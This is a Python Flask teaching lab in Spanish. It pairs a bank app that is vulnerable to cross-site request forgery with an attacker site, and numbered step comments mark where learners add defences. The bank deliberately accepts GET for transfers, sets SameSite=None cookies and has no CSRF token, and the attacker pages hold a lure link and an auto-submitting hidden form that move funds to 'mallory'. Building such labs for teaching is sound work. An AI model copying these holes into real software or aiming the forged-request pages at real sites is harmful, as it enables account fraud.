"""Banco vulnerable a CSRF (puerto 5000) y sitio del atacante (puerto 5001)."""

import secrets
import threading

from flask import Flask, abort, redirect, render_template_string, request, session

bank = Flask("banco")
bank.secret_key = secrets.token_bytes(32)
# Paso 4: SameSite=None permite que la cookie viaje desde cualquier sitio.
bank.config.update(SESSION_COOKIE_SAMESITE="None", SESSION_COOKIE_SECURE=True, SESSION_COOKIE_HTTPONLY=True)
balance = {"ana": 1_000_000, "mallory": 0}

PAGE = """<!doctype html><html lang="es"><title>Banco</title><h1>Banco</h1>
{% if user %}<p>{{ user }}: {{ balance[user] }}</p>
<form action="/transferir" method="post">
<input name="para" value="luis" aria-label="Para"><input name="valor" value="1000" aria-label="Valor">
<button>Transferir</button></form>{% else %}<a href="/entrar">Entrar como Ana</a>{% endif %}</html>"""


@bank.get("/")
def home():
    return render_template_string(PAGE, user=session.get("user"), balance=balance)


@bank.get("/entrar")
def login():
    session["user"] = "ana"
    # Paso 5: guarda un token aleatorio en session["csrf"].
    return redirect("/")


# Paso 3: una acción no debe aceptar GET.
@bank.route("/transferir", methods=["GET", "POST"])
def transfer():
    if "user" not in session:
        abort(401)
    # Paso 5: rechaza con abort(403) si el token del formulario no coincide.
    target, amount = request.values["para"], int(request.values["valor"])
    if not 0 < amount <= balance[session["user"]]:
        abort(400)
    balance[session["user"]] -= amount
    balance[target] = balance.get(target, 0) + amount
    print(f"TRANSFERENCIA de {amount} a {target}. Sec-Fetch-Site: {request.headers.get('Sec-Fetch-Site')}", flush=True)
    return redirect("/")


attacker = Flask("atacante")
BANK = "http://localhost:5000/transferir"


@attacker.get("/enlace")
def link():
    return f'<!doctype html><html lang="es"><h1>Ganaste</h1><a href="{BANK}?para=mallory&valor=50000">Ver premio</a></html>'


@attacker.get("/formulario")
def form():
    return f"""<!doctype html><html lang="es"><h1>Cargando fotos…</h1>
    <form action="{BANK}" method="post"><input type="hidden" name="para" value="mallory">
    <input type="hidden" name="valor" value="70000"></form><script>document.forms[0].submit()</script></html>"""


if __name__ == "__main__":
    threading.Thread(target=lambda: attacker.run(host="0.0.0.0", port=5001), daemon=True).start()
    bank.run(host="0.0.0.0", port=5000)
